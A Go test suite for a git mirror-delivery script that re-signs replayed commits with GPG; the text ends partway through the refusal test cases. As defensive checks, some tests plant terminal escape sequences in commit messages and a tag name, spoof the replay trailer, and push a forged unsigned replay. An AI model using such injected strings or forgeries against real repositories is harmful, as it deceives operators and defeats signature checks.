package picdeliver

import (
	"os"
	"os/exec"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/iterion-cloud/iterion/internal/gittest"
	"github.com/iterion-cloud/iterion/internal/testfs"
)

const (
	operatorEmail = "test@iterion.invalid"
	trailer       = "GitHub-Commit: "
	recordKey     = "pic-delivery.pic/main.tip"
)

// sourceEnv makes a source commit look like one of GitHub's squash merges:
// written by someone other than the operator, committed by GitHub.
var sourceEnv = []string{
	"GIT_AUTHOR_NAME=Source Author",
	"GIT_AUTHOR_EMAIL=author@example.invalid",
	"GIT_AUTHOR_DATE=1700000000 +0100",
	"GIT_COMMITTER_NAME=GitHub",
	"GIT_COMMITTER_EMAIL=noreply@github.com",
	"GIT_COMMITTER_DATE=1700000100 +0100",
}

// scriptEnvVar names another copy of scripts/pic/deliver.sh to test, so that
// a mutant can be run against these cases without touching the tree.
const scriptEnvVar = "PICDELIVER_SCRIPT"

func script(t *testing.T) string {
	t.Helper()
	path := os.Getenv(scriptEnvVar)
	if path == "" {
		path = filepath.Join("..", "..", "scripts", "pic", "deliver.sh")
	}
	abs, err := filepath.Abs(path)
	if err != nil {
		t.Fatal(err)
	}
	if body, err := os.ReadFile(abs); err != nil || len(body) == 0 { // #nosec G304 -- the script under test
		t.Fatalf("read %s: %v (%d bytes)", abs, err, len(body))
	}
	return abs
}

func requireTools(t *testing.T) {
	t.Helper()
	for _, tool := range []string{"bash", "git", "gpg", "gpgconf"} {
		if _, err := exec.LookPath(tool); err != nil {
			if os.Getenv("CI") != "" {
				t.Fatalf("%s is required in CI: skipping here would hide a regression of deliver.sh", tool)
			}
			t.Skipf("%s not found", tool)
		}
	}
}

// fixture is a source forge, a target forge holding the first mirror, and
// an operator clone that delivers from one to the other.
type fixture struct {
	root, src, pic, dev, op, gnupg string
	key, other                     string   // fingerprints of the delivery key and of a second key
	signer                         string   // the key the replays under test must be signed by
	accepted                       []string // every key whose signature may stand in the target history
	c1, c2                         string   // the first mirror's commits: c1 is the root, c2 the tip
}

// git runs git in dir with env appended to the test environment and returns
// its trimmed output, failing the test when git fails.
func (f *fixture) git(t *testing.T, dir string, env []string, args ...string) string {
	t.Helper()
	out, err := f.gitStdin(dir, "", env, args...)
	if err != nil {
		t.Fatalf("git %s in %s: %v\n%s", strings.Join(args, " "), dir, err, out)
	}
	return strings.TrimSpace(out)
}

func (f *fixture) gitStdin(dir, stdin string, env []string, args ...string) (string, error) {
	cmd := gittest.Cmd(dir, args...)
	cmd.Env = append(cmd.Env, "GNUPGHOME="+f.gnupg)
	cmd.Env = append(cmd.Env, env...)
	if stdin != "" {
		cmd.Stdin = strings.NewReader(stdin)
	}
	out, err := cmd.CombinedOutput()
	return string(out), err
}

// object returns the raw object sha of kind in repo, byte for byte.
func (f *fixture) object(t *testing.T, repo, kind, sha string) string {
	t.Helper()
	out, err := gittest.Cmd(repo, "cat-file", kind, sha).Output()
	if err != nil {
		t.Fatalf("cat-file %s %s in %s: %v", kind, sha, repo, err)
	}
	return string(out)
}

func headerAndMessage(raw string) (string, string) {
	header, message, _ := strings.Cut(raw, "\n\n")
	return header, message
}

func headerLine(header, field string) string {
	for _, line := range strings.Split(header, "\n") {
		if strings.HasPrefix(line, field+" ") {
			return line
		}
	}
	return ""
}

// signers returns the fingerprints of the valid signatures on sha, read
// from gpg's status lines: the signing key and its primary key.
func (f *fixture) signers(t *testing.T, repo, kind, sha string) []string {
	t.Helper()
	cmd := gittest.Cmd(repo, "verify-"+kind, "--raw", sha)
	cmd.Env = append(cmd.Env, "GNUPGHOME="+f.gnupg)
	out, err := cmd.CombinedOutput()
	if err != nil {
		t.Errorf("verify-%s %s: %v\n%s", kind, sha, err, out)
		return nil
	}
	var fprs []string
	for _, line := range strings.Split(string(out), "\n") {
		fields := strings.Fields(line)
		if len(fields) >= 3 && fields[0] == "[GNUPG:]" && fields[1] == "VALIDSIG" {
			fprs = append(fprs, fields[2], fields[len(fields)-1])
		}
	}
	return fprs
}

func genKey(t *testing.T, gnupg, uid, algo string, usage ...string) string {
	t.Helper()
	gpg := func(args ...string) string {
		cmd := exec.Command("gpg", append([]string{"--batch", "--utf8-strings"}, args...)...) // #nosec G204 -- a throwaway keyring of this test
		cmd.Env = append(os.Environ(), "GNUPGHOME="+gnupg)
		out, err := cmd.CombinedOutput()
		if err != nil {
			t.Fatalf("gpg %s: %v\n%s", strings.Join(args, " "), err, out)
		}
		return string(out)
	}
	use := "sign"
	if len(usage) > 0 {
		use = usage[0]
	}
	gpg("--pinentry-mode", "loopback", "--passphrase", "", "--quick-gen-key", uid, algo, use, "never")
	want := false
	for _, line := range strings.Split(gpg("--with-colons", "--list-secret-keys", uid), "\n") {
		fields := strings.Split(line, ":")
		switch {
		case fields[0] == "sec":
			want = true
		case fields[0] == "fpr" && want && len(fields) > 9:
			return fields[9]
		}
	}
	t.Fatalf("no fingerprint for %s", uid)
	return ""
}

// commit commits a new file named name on the dev repository's current
// branch, with message as written, as GitHub would.
func (f *fixture) commit(t *testing.T, name, message string) string {
	t.Helper()
	if err := os.WriteFile(filepath.Join(f.dev, name), []byte(name+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	msg := filepath.Join(f.root, "msg-"+name)
	if err := os.WriteFile(msg, []byte(message), 0o600); err != nil {
		t.Fatal(err)
	}
	f.git(t, f.dev, nil, "add", name)
	f.git(t, f.dev, sourceEnv, "commit", "-q", "--cleanup=verbatim", "--allow-empty-message", "-F", msg)
	return f.git(t, f.dev, nil, "rev-parse", "HEAD")
}

// rawCommit writes a commit object by hand on top of the dev repository's
// HEAD, keeping its tree: the shapes git commit would refuse or rewrite.
func (f *fixture) rawCommit(t *testing.T, author, extraHeaders, message string) string {
	t.Helper()
	tree := f.git(t, f.dev, nil, "rev-parse", "HEAD^{tree}")
	parent := f.git(t, f.dev, nil, "rev-parse", "HEAD")
	body := "tree " + tree + "\nparent " + parent + "\nauthor " + author +
		"\ncommitter GitHub <noreply@github.com> 1700000100 +0100\n" + extraHeaders + "\n" + message
	out, err := f.gitStdin(f.dev, body, nil, "hash-object", "-t", "commit", "-w", "--literally", "--stdin")
	if err != nil {
		t.Fatalf("hash-object: %v\n%s", err, out)
	}
	sha := strings.TrimSpace(out)
	f.git(t, f.dev, nil, "reset", "-q", "--hard", sha)
	return sha
}

func (f *fixture) bare(t *testing.T, name string) string {
	t.Helper()
	dir := filepath.Join(f.root, name)
	f.git(t, f.root, nil, "init", "-q", "--bare", "-b", "main", dir)
	for _, kv := range [][2]string{{"gc.auto", "0"}, {"receive.autogc", "false"}, {"maintenance.auto", "false"}} {
		f.git(t, dir, nil, "config", kv[0], kv[1])
	}
	return dir
}

// newFixture builds the source with history c1-c2 mirrored on the target,
// then source work the target lacks: c3 (whose message holds a `---` rule
// and ends with a trailer) tagged lw, a side commit off c2, c4 tagged v2,
// and the merge of the side branch.
func newFixture(t *testing.T) *fixture {
	t.Helper()
	f := emptyFixture(t)
	f.commit(t, "c3", "subject three\n\nbody\n---\nafter the rule\n\nCo-Authored-By: X <x@example.invalid>\n")
	f.git(t, f.dev, nil, "tag", "lw")
	f.git(t, f.dev, nil, "checkout", "-q", "-b", "side", f.c2)
	f.commit(t, "s1", "side work\n")
	f.git(t, f.dev, nil, "checkout", "-q", "main")
	f.commit(t, "c4", "subject four\n")
	f.git(t, f.dev, nil, "tag", "-a", "v2", "-m", "release v2")
	f.git(t, f.dev, sourceEnv, "merge", "-q", "--no-ff", "-m", "Merge side", "side")
	f.publish(t)
	return f
}

// emptyFixture is newFixture before any source work past the mirror.
func emptyFixture(t *testing.T) *fixture {
	t.Helper()
	requireTools(t)
	f := &fixture{root: t.TempDir()}
	f.gnupg = filepath.Join(f.root, "g")
	// Without /run/user, gpg-agent puts its sockets there, and a socket path
	// is capped at 108 bytes.
	if len(f.gnupg+"/S.gpg-agent.browser") >= 108 {
		t.Fatalf("GNUPGHOME %s is too long for gpg-agent's sockets: shorten the test name", f.gnupg)
	}
	if err := os.Mkdir(f.gnupg, 0o700); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() {
		cmd := exec.Command("gpgconf", "--kill", "gpg-agent")
		cmd.Env = append(os.Environ(), "GNUPGHOME="+f.gnupg)
		if out, err := cmd.CombinedOutput(); err != nil {
			t.Errorf("stop the test's gpg-agent: %v\n%s", err, out)
		}
	})
	f.key = genKey(t, f.gnupg, "iterion test <"+operatorEmail+">", "rsa3072")
	f.other = genKey(t, f.gnupg, "other signer <other@iterion.invalid>", "rsa3072")
	f.signer = f.key
	f.accepted = []string{f.key, f.other}

	f.src = f.bare(t, "src.git")
	f.pic = f.bare(t, "pic.git")
	f.dev = filepath.Join(f.root, "dev")
	if err := os.Mkdir(f.dev, 0o755); err != nil {
		t.Fatal(err)
	}
	f.c1 = gittest.InitRepo(t, f.dev)
	f.git(t, f.dev, nil, "tag", "-a", "v1", "-m", "release v1")
	f.c2 = f.commit(t, "c2", "subject two\n")
	f.git(t, f.dev, nil, "push", "-q", f.src, "main", "v1")
	f.git(t, f.dev, nil, "push", "-q", f.pic, "main", "v1")

	f.op = filepath.Join(f.root, "op")
	f.git(t, f.root, nil, "init", "-q", "-b", "main", f.op)
	for _, kv := range [][2]string{{"gc.auto", "0"}, {"maintenance.auto", "false"}, {"user.signingkey", f.key}} {
		f.git(t, f.op, nil, "config", kv[0], kv[1])
	}
	f.git(t, f.op, nil, "remote", "add", "origin", f.src)
	f.git(t, f.op, nil, "remote", "add", "pic", f.pic)
	return f
}

// publish pushes the dev repository's main and tags to the source.
func (f *fixture) publish(t *testing.T) {
	t.Helper()
	f.git(t, f.dev, nil, "push", "-q", "-f", "--tags", f.src, "main")
}

type result struct {
	stdout, stderr string
	code           int
}

func (f *fixture) deliver(t *testing.T, path string, env []string, args ...string) result {
	t.Helper()
	return f.deliverIn(t, f.op, path, env, args...)
}

// deliverIn runs the script from the operator clone dir. After every
// successful push, the target history must meet the guarantee.
func (f *fixture) deliverIn(t *testing.T, dir, path string, env []string, args ...string) result {
	t.Helper()
	res := f.run(t, dir, path, env, args...)
	if res.code == 0 && slices.Contains(args, "--push") {
		f.checkHistory(t)
	}
	return res
}

// operator makes another operator clone of the source and the target.
func (f *fixture) operator(t *testing.T, name string) string {
	t.Helper()
	dir := filepath.Join(f.root, name)
	f.git(t, f.root, nil, "init", "-q", "-b", "main", dir)
	for _, kv := range [][2]string{{"gc.auto", "0"}, {"maintenance.auto", "false"}, {"user.signingkey", f.key}} {
		f.git(t, dir, nil, "config", kv[0], kv[1])
	}
	f.git(t, dir, nil, "remote", "add", "origin", f.src)
	f.git(t, dir, nil, "remote", "add", "pic", f.pic)
	return dir
}

// addSigningSubkey adds a signing subkey to primary and returns its
// fingerprint.
func (f *fixture) addSigningSubkey(t *testing.T, primary string) string {
	t.Helper()
	f.gpg(t, "--quick-add-key", primary, "rsa3072", "sign", "never")
	cmd := exec.Command("gpg", "--batch", "--with-colons", "--list-secret-keys", primary) // #nosec G204 -- a throwaway keyring of this test
	cmd.Env = append(os.Environ(), "GNUPGHOME="+f.gnupg)
	out, err := cmd.Output()
	if err != nil {
		t.Fatal(err)
	}
	last, sub := "", false
	for _, line := range strings.Split(string(out), "\n") {
		fields := strings.Split(line, ":")
		switch {
		case fields[0] == "ssb":
			sub = true
		case fields[0] == "fpr" && sub && len(fields) > 9:
			last, sub = fields[9], false
		}
	}
	if last == "" {
		t.Fatalf("no subkey on %s", primary)
	}
	return last
}

func (f *fixture) run(t *testing.T, dir, path string, env []string, args ...string) result {
	t.Helper()
	cmd := exec.Command("bash", append([]string{path}, args...)...) // #nosec G204 -- the script under test
	cmd.Dir = dir
	cmd.Env = append(gittest.Env(), "GNUPGHOME="+f.gnupg)
	cmd.Env = append(cmd.Env, env...)
	var out, errb strings.Builder
	cmd.Stdout = &out
	cmd.Stderr = &errb
	res := result{}
	if err := cmd.Run(); err != nil {
		exit, ok := err.(*exec.ExitError)
		if !ok {
			t.Fatalf("run %s: %v\nstderr: %s", path, err, errb.String())
		}
		res.code = exit.ExitCode()
	}
	res.stdout, res.stderr = out.String(), errb.String()
	return res
}

func (r result) expect(t *testing.T, code int) {
	t.Helper()
	if r.code != code {
		t.Fatalf("exit %d, want %d\nstdout: %s\nstderr: %s", r.code, code, r.stdout, r.stderr)
	}
}

func (f *fixture) refs(t *testing.T, repo string) string {
	t.Helper()
	return f.git(t, repo, nil, "for-each-ref", "--format=%(objectname) %(refname)")
}

// replays maps each source commit replayed on the target to its replay, read
// from the last line of the target's commit messages.
func (f *fixture) replays(t *testing.T) map[string]string {
	t.Helper()
	got := map[string]string{}
	for _, sha := range strings.Fields(f.git(t, f.pic, nil, "rev-list", "main")) {
		_, message := headerAndMessage(f.object(t, f.pic, "commit", sha))
		lines := strings.Split(strings.TrimSuffix(message, "\n"), "\n")
		if last := lines[len(lines)-1]; strings.HasPrefix(last, trailer) {
			got[strings.TrimPrefix(last, trailer)] = sha
		}
	}
	return got
}

// checkAll checks every source commit of from..main against its replay and
// the target tip against the source tip.
func (f *fixture) checkAll(t *testing.T, from string, counterpart map[string]string) map[string]string {
	t.Helper()
	replays := f.replays(t)
	for s, r := range replays {
		counterpart[s] = r
	}
	srcMain := f.git(t, f.src, nil, "rev-parse", "main")
	for _, s := range strings.Fields(f.git(t, f.src, nil, "rev-list", "--reverse", from+".."+srcMain)) {
		if replays[s] == "" {
			t.Errorf("source commit %s has no replay", s)
			continue
		}
		f.checkReplay(t, s, replays[s], counterpart)
	}
	if got, want := f.git(t, f.pic, nil, "rev-parse", "main"), replays[srcMain]; got != want {
		t.Errorf("target main %s, want the replay %s of the source tip", got, want)
	}
	f.checkHistory(t)
	return replays
}

// checkReplay fails the test unless replay is src re-signed: the same tree,
// author line and message, the trailer as last line, the operator as
// committer, no other header, the target counterparts as parents, and a good
// signature by the key.
func (f *fixture) checkReplay(t *testing.T, src, replay string, counterpart map[string]string) {
	t.Helper()
	srcHeader, srcMessage := headerAndMessage(f.object(t, f.src, "commit", src))
	header, message := headerAndMessage(f.object(t, f.pic, "commit", replay))
	if got, want := headerLine(header, "tree"), headerLine(srcHeader, "tree"); got != want {
		t.Errorf("replay %s of %s: %q, want %q", replay, src, got, want)
	}
	if got, want := headerLine(header, "author"), headerLine(srcHeader, "author"); got != want {
		t.Errorf("replay %s of %s: %q, want %q", replay, src, got, want)
	}
	if got := headerLine(header, "committer"); !strings.HasPrefix(got, "committer iterion test <"+operatorEmail+"> ") {
		t.Errorf("replay %s of %s: %q, want the operator", replay, src, got)
	}
	var keys []string
	for _, line := range strings.Split(header, "\n") {
		if !strings.HasPrefix(line, " ") {
			keys = append(keys, strings.Fields(line)[0])
		}
	}
	var wantKeys []string
	wantKeys = append(wantKeys, "tree")
	var want []string
	for _, line := range strings.Split(srcHeader, "\n") {
		if p, ok := strings.CutPrefix(line, "parent "); ok {
			want = append(want, counterpart[p])
			wantKeys = append(wantKeys, "parent")
		}
	}
	wantKeys = append(wantKeys, "author", "committer", "gpgsig")
	if strings.Join(keys, " ") != strings.Join(wantKeys, " ") {
		t.Errorf("replay %s of %s: headers %v, want %v", replay, src, keys, wantKeys)
	}
	body := strings.TrimRight(srcMessage, "\n")
	line := trailer + src + "\n"
	if message != body+"\n"+line && message != body+"\n\n"+line && (body != "" || message != line) {
		t.Errorf("replay %s of %s: message %q, want %q then the trailer line", replay, src, message, body)
	}
	var got []string
	for _, l := range strings.Split(header, "\n") {
		if p, ok := strings.CutPrefix(l, "parent "); ok {
			got = append(got, p)
		}
	}
	if strings.Join(got, " ") != strings.Join(want, " ") {
		t.Errorf("replay %s of %s: parents %v, want %v", replay, src, got, want)
	}
	if got := f.signers(t, f.pic, "commit", replay); len(got) != 2 || got[1] != f.signer {
		t.Errorf("replay %s of %s: signed by %v, want %s", replay, src, got, f.signer)
	}
}

// checkDigest fails the test unless obj on the target is signed over SHA-512
// (OpenPGP hash algorithm 10).
func (f *fixture) checkDigest(t *testing.T, kind, obj string) {
	t.Helper()
	out, _ := f.gitStdin(f.pic, "", nil, "verify-"+kind, "--raw", obj)
	for _, line := range strings.Split(out, "\n") {
		if fields := strings.Fields(line); len(fields) > 9 && fields[1] == "VALIDSIG" && fields[9] != "10" {
			t.Errorf("%s %s signed over OpenPGP hash algorithm %s, want 10 (SHA-512)", kind, obj, fields[9])
		}
	}
}

// validSigner returns the primary fingerprint of the one valid signature on
// sha, whether or not its key is still valid, or "".
func (f *fixture) validSigner(repo, kind, sha string) string {
	cmd := gittest.Cmd(repo, "verify-"+kind, "--raw", sha)
	cmd.Env = append(cmd.Env, "GNUPGHOME="+f.gnupg)
	out, _ := cmd.CombinedOutput() // the status lines decide; an expired key fails the exit code
	var found []string
	for _, line := range strings.Split(string(out), "\n") {
		fields := strings.Fields(line)
		if len(fields) >= 3 && fields[0] == "[GNUPG:]" && fields[1] == "VALIDSIG" {
			found = append(found, fields[len(fields)-1])
		}
	}
	if len(found) != 1 {
		return ""
	}
	return found[0]
}

// checkHistory is the guarantee: every commit the target branch holds is a
// commit of the source's main as is, or the replay of one (same tree and
// author line, its trailer naming it) signed by an accepted key.
func (f *fixture) checkHistory(t *testing.T) {
	t.Helper()
	srcMain := f.git(t, f.src, nil, "rev-parse", "main")
	for _, c := range strings.Fields(f.git(t, f.pic, nil, "rev-list", "main")) {
		if _, err := f.gitStdin(f.src, "", nil, "merge-base", "--is-ancestor", c, srcMain); err == nil {
			continue
		}
		header, message := headerAndMessage(f.object(t, f.pic, "commit", c))
		lines := strings.Split(strings.TrimSuffix(message, "\n"), "\n")
		src, ok := strings.CutPrefix(lines[len(lines)-1], trailer)
		if !ok {
			t.Errorf("target commit %s is neither a source commit nor a replay", c)
			continue
		}
		if _, err := f.gitStdin(f.src, "", nil, "merge-base", "--is-ancestor", src, srcMain); err != nil {
			t.Errorf("target commit %s replays %s, which the source's main does not hold", c, src)
			continue
		}
		srcHeader, _ := headerAndMessage(f.object(t, f.src, "commit", src))
		if headerLine(header, "tree") != headerLine(srcHeader, "tree") || headerLine(header, "author") != headerLine(srcHeader, "author") {
			t.Errorf("target commit %s does not carry the tree and author line of %s", c, src)
		}
		signer := f.validSigner(f.pic, "commit", c)
		if !slices.Contains(f.accepted, signer) {
			t.Errorf("target commit %s is signed by %q, not by an accepted key %v", c, signer, f.accepted)
		}
	}
}

// tagMessage returns the raw message of tag name in repo without the
// signature git finds in it.
func (f *fixture) tagMessage(t *testing.T, repo, name string) string {
	t.Helper()
	_, message := headerAndMessage(f.object(t, repo, "tag", "refs/tags/"+name))
	signature, err := gittest.Cmd(repo, "for-each-ref", "--format=%(contents:signature)", "refs/tags/"+name).Output()
	if err != nil {
		t.Fatal(err)
	}
	// for-each-ref ends its line with a newline of its own.
	sig := strings.TrimSuffix(string(signature), "\n")
	if !strings.HasSuffix(message, sig) {
		t.Fatalf("tag %s: message %q does not end with the signature %q", name, message, sig)
	}
	return strings.TrimSuffix(message, sig)
}

func (f *fixture) gpg(t *testing.T, args ...string) {
	t.Helper()
	cmd := exec.Command("gpg", append([]string{"--batch", "--pinentry-mode", "loopback", "--passphrase", ""}, args...)...) // #nosec G204 -- a throwaway keyring of this test
	cmd.Env = append(os.Environ(), "GNUPGHOME="+f.gnupg)
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("gpg %s: %v\n%s", strings.Join(args, " "), err, out)
	}
}

// signerWrapper installs, as the operator's gpg program, a script that runs
// action the first time a signature is made (after the fetch, before the
// push), then hands over to gpg.
func (f *fixture) signerWrapper(t *testing.T, action string) {
	t.Helper()
	wrapper := filepath.Join(f.root, "gpg-wrapper")
	once := filepath.Join(f.root, "gpg-wrapper.done")
	body := "#!/bin/sh\ncase \" $* \" in *\" -bsau \"*) if [ ! -e '" + once + "' ]; then : > '" + once + "'; " + action + " || exit 1; fi ;; esac\nexec gpg \"$@\"\n"
	testfs.WriteExecutable(t, wrapper, []byte(body))
	f.git(t, f.op, nil, "config", "gpg.program", wrapper)
}

func TestDeliversReSignedReplays(t *testing.T) {
	t.Parallel()
	f := newFixture(t)
	before := f.refs(t, f.pic)

	dry := f.deliver(t, script(t), nil)
	dry.expect(t, 0)
	if !strings.Contains(dry.stdout, "dry run, nothing pushed") {
		t.Errorf("dry run stdout %q", dry.stdout)
	}
	if got := f.refs(t, f.pic); got != before {
		t.Fatalf("the dry run changed the target:\n%s\nwant\n%s", got, before)
	}

	f.deliver(t, script(t), nil, "--push").expect(t, 0)
	counterpart := map[string]string{f.c1: f.c1, f.c2: f.c2}
	replays := f.checkAll(t, f.c2, counterpart)
	if len(replays) != 4 {
		t.Fatalf("replays %v, want 4", replays)
	}
	c3 := f.git(t, f.src, nil, "rev-parse", "lw")
	if _, message := headerAndMessage(f.object(t, f.pic, "commit", replays[c3])); !strings.Contains(message, "\n---\nafter the rule\n\nCo-Authored-By: X <x@example.invalid>\n"+trailer) {
		t.Errorf("c3's replay message %q: the trailer must join its trailer block, after the rule", message)
	}

	if got, want := f.git(t, f.pic, nil, "rev-parse", "refs/tags/v1"), f.git(t, f.src, nil, "rev-parse", "refs/tags/v1"); got != want {
		t.Errorf("tag v1 %s, want the mirrored %s untouched", got, want)
	}
	if got := f.git(t, f.pic, nil, "cat-file", "-t", "refs/tags/lw"); got != "commit" {
		t.Errorf("tag lw is a %s, want a lightweight tag", got)
	}
	if got := f.git(t, f.pic, nil, "rev-parse", "refs/tags/lw"); got != replays[c3] {
		t.Errorf("tag lw on %s, want the replay %s", got, replays[c3])
	}
	v2 := f.git(t, f.pic, nil, "rev-parse", "refs/tags/v2")
	c4 := f.git(t, f.src, nil, "rev-parse", "v2^{commit}")
	header, message := headerAndMessage(f.object(t, f.pic, "tag", v2))
	if headerLine(header, "object") != "object "+replays[c4] || headerLine(header, "tag") != "tag v2" ||
		!strings.HasPrefix(headerLine(header, "tagger"), "tagger iterion test <"+operatorEmail+"> ") {
		t.Errorf("tag v2 header %q, want it on %s, tagged by the operator", header, replays[c4])
	}
	if !strings.HasPrefix(message, "release v2\n-----BEGIN PGP SIGNATURE-----") {
		t.Errorf("tag v2 message %q, want the source message then the signature", message)
	}
	if got := f.signers(t, f.pic, "tag", v2); len(got) != 2 || got[1] != f.key {
		t.Errorf("tag v2 signed by %v, want %s", got, f.key)
	}
	f.checkDigest(t, "commit", "main")
	f.checkDigest(t, "tag", v2)

	delivered := f.refs(t, f.pic)
	again := f.deliver(t, script(t), nil, "--push")
	again.expect(t, 0)
	if !strings.Contains(again.stdout, "nothing to deliver") || f.refs(t, f.pic) != delivered {
		t.Errorf("second delivery stdout %q changed the target or delivered again", again.stdout)
	}

	tip := f.git(t, f.pic, nil, "rev-parse", "main")
	srcTip := f.git(t, f.src, nil, "rev-parse", "main")
	c5 := f.commit(t, "c5", "subject five\n")
	f.publish(t)
	f.deliver(t, script(t), nil, "--push").expect(t, 0)
	next := f.checkAll(t, srcTip, counterpart)
	if next[c5] == "" {
		t.Fatalf("replays after c5 %v, want c5 added", next)
	}
	if got := f.git(t, f.pic, nil, "rev-parse", next[c5]+"^"); got != tip {
		t.Errorf("c5's replay sits on %s, want the previous delivery %s", got, tip)
	}
}

// The shapes real GitHub messages, authors and tags take must replay byte for
// byte, and the next delivery must still find where this one stopped.
func TestDeliversHardShapes(t *testing.T) {
	t.Parallel()
	f := emptyFixture(t)
	release := f.commit(t, "rel", "chore: release v1.2.3\n")
	f.commit(t, "sep", "message with \x1e and \x1f bytes\n\nbody \x1e\x1f\n")
	f.commit(t, "spoof", "quotes a replay\n\n"+trailer+strings.Repeat("a", 40)+"\n")
	f.commit(t, "crlf", "windows subject\r\n\r\nbody\r\n")
	f.commit(t, "empty", "")
	f.commit(t, "esc", "subject \x1b[2K\x1b[1Arewritten\n")
	f.commit(t, "csi", "subject \u009b2Kthrough C1\n")
	f.commit(t, "nested-csi", "subject \xc2\xc2\x9b\x9b2K nested C1\n")
	f.git(t, f.dev, nil, "tag", "v\xc2\xc2\x9b\x9b2Kx")
	latin1 := f.rawCommit(t, "Caf\xe9 Author <cafe@example.invalid> 1700000000 +0100", "", "an author line that is not UTF-8\n")
	crud := f.rawCommit(t, "Smith, John, <john@example.invalid> 1700000000 -0230", "", "a name git would rewrite\n")
	// A branch off c1, older than the target tip: its parent is on the
	// target as is.
	f.git(t, f.dev, nil, "checkout", "-q", "-b", "old-side", f.c1)
	f.commit(t, "old-side", "work based on the root\n")
	f.git(t, f.dev, nil, "checkout", "-q", "main")
	f.git(t, f.dev, sourceEnv, "merge", "-q", "--no-ff", "-m", "Merge old-side", "old-side")
	f.git(t, f.dev, nil, "checkout", "-q", "--orphan", "import")
	f.commit(t, "imported", "an imported root\n")
	f.git(t, f.dev, nil, "checkout", "-q", "main")
	f.git(t, f.dev, sourceEnv, "merge", "-q", "--no-ff", "--allow-unrelated-histories", "-m", "Merge the import", "import")
	msg := filepath.Join(f.root, "tagmsg")
	tagBody := "Release notes\n-----BEGIN PGP SIGNATURE-----\nnot a signature\n-----END PGP SIGNATURE-----\nKnown issue: do NOT deploy on Fridays\n"
	if err := os.WriteFile(msg, []byte(tagBody), 0o600); err != nil {
		t.Fatal(err)
	}
	f.git(t, f.dev, nil, "tag", "-s", "-u", f.other, "-F", msg, "signed-release")
	// The GitHub API stores a tag message without a final newline.
	bare := filepath.Join(f.root, "baremsg")
	if err := os.WriteFile(bare, []byte("v9.9.9"), 0o600); err != nil {
		t.Fatal(err)
	}
	f.git(t, f.dev, nil, "tag", "-a", "--cleanup=verbatim", "-F", bare, "v9.9.9")
	f.git(t, f.dev, nil, "tag", "-a", "-m", "a plain message", "rel-----BEGIN")
	f.publish(t)

	// The operator's UTF-8 locale must not change how bytes are read.
	res := f.deliver(t, script(t), []string{"LC_ALL=C.UTF-8", "LANG=C.UTF-8"}, "--push")
	res.expect(t, 0)
	if strings.ContainsAny(res.stdout+res.stderr, "\x1b\x1e\x1f") || strings.Contains(res.stdout+res.stderr, "\u009b") {
		t.Errorf("control bytes reached the terminal: %q", res.stdout)
	}
	for _, name := range []string{"signed-release", "rel-----BEGIN"} {
		if !strings.Contains(res.stderr, "tag "+name+": its name or message holds '-----BEGIN'") {
			t.Errorf("stderr %q, want the GitLab warning on %s", res.stderr, name)
		}
	}
	counterpart := map[string]string{f.c1: f.c1, f.c2: f.c2}
	replays := f.checkAll(t, f.c2, counterpart)
	if got := f.git(t, f.pic, nil, "log", "-1", "--format=%s", replays[release]); got != "chore: release v1.2.3" {
		t.Errorf("release replay subject %q: the trailer line must not join a one-line message", got)
	}
	crudHeader, _ := headerAndMessage(f.object(t, f.pic, "commit", replays[crud]))
	if got, want := headerLine(crudHeader, "author"), "author Smith, John, <john@example.invalid> 1700000000 -0230"; got != want {
		t.Errorf("crud author replayed as %q, want %q", got, want)
	}
	if got, want := f.tagMessage(t, f.pic, "signed-release"), f.tagMessage(t, f.src, "signed-release"); got != want || !strings.Contains(got, "Known issue") {
		t.Errorf("signed-release message %q, want the source's %q as git cuts it", got, want)
	}
	if got := f.signers(t, f.pic, "tag", "signed-release"); len(got) != 2 || got[1] != f.key {
		t.Errorf("signed-release signed by %v, want %s", got, f.key)
	}
	if got := f.tagMessage(t, f.pic, "v9.9.9"); got != "v9.9.9\n" {
		t.Errorf("v9.9.9 message %q, want the source's with the newline its signature needs", got)
	}
	if got := f.signers(t, f.pic, "tag", "v9.9.9"); len(got) != 2 || got[1] != f.key {
		t.Errorf("v9.9.9 signed by %v, want %s", got, f.key)
	}
	latinHeader, _ := headerAndMessage(f.object(t, f.pic, "commit", replays[latin1]))
	if got, want := headerLine(latinHeader, "author"), "author Caf\xe9 Author <cafe@example.invalid> 1700000000 +0100"; got != want {
		t.Errorf("latin-1 author replayed as %q, want %q", got, want)
	}

	srcTip := f.git(t, f.src, nil, "rev-parse", "main")
	f.commit(t, "after", "after the hard shapes\n")
	f.publish(t)
	f.deliver(t, script(t), nil, "--push").expect(t, 0)
	f.checkAll(t, srcTip, counterpart)
}

func TestRefusesBeforePushing(t *testing.T) {
	t.Parallel()
	for _, c := range []struct {
		name  string
		setup func(t *testing.T, f *fixture) []string
		args  []string
		want  string
	}{
		{"rewritten", func(t *testing.T, f *fixture) []string {
			f.deliver(t, script(t), nil, "--push").expect(t, 0)
			f.git(t, f.dev, nil, "checkout", "-q", "--orphan", "fresh")
			f.commit(t, "fresh", "a new history\n")
			f.git(t, f.dev, nil, "push", "-q", "-f", f.src, "fresh:main")
			return nil
		}, nil, "the source history was rewritten"},
		{"foreign", func(t *testing.T, f *fixture) []string {
			f.git(t, f.dev, nil, "checkout", "-q", "-b", "foreign", f.c2)
			f.commit(t, "foreign", "pushed to the target by hand\n")
			f.git(t, f.dev, nil, "push", "-q", f.pic, "foreign:main")
			return nil
		}, nil, "is neither a replay nor a commit of origin/main"},
		{"forged", func(t *testing.T, f *fixture) []string {
			// Everything a replay of c4 carries but the delivery key's
			// signature: only the signature can tell it apart.
			c4 := f.git(t, f.src, nil, "rev-parse", "v2^{commit}")
			msg := filepath.Join(f.root, "msg-forged")
			if err := os.WriteFile(msg, []byte("subject four\n\n"+trailer+c4+"\n"), 0o600); err != nil {
				t.Fatal(err)
			}
			forged := f.git(t, f.dev, sourceEnv, "commit-tree", c4+"^{tree}", "-p", f.c2, "-F", msg)
			f.git(t, f.dev, nil, "push", "-q", f.pic, forged+":refs/heads/main")
			return nil
		}, nil, "signature does not verify"},
		{"other-key", func(t *testing.T, f *fixture) []string {
			f.deliverIn(t, f.operator(t, "op2"), script(t), []string{"GIT_COMMITTER_NAME=other signer", "GIT_COMMITTER_EMAIL=other@iterion.invalid"},
				"--push", "--key", f.other).expect(t, 0)
			f.commit(t, "next", "next work\n")
			f.publish(t)
			return nil
		}, nil, ", not by "},
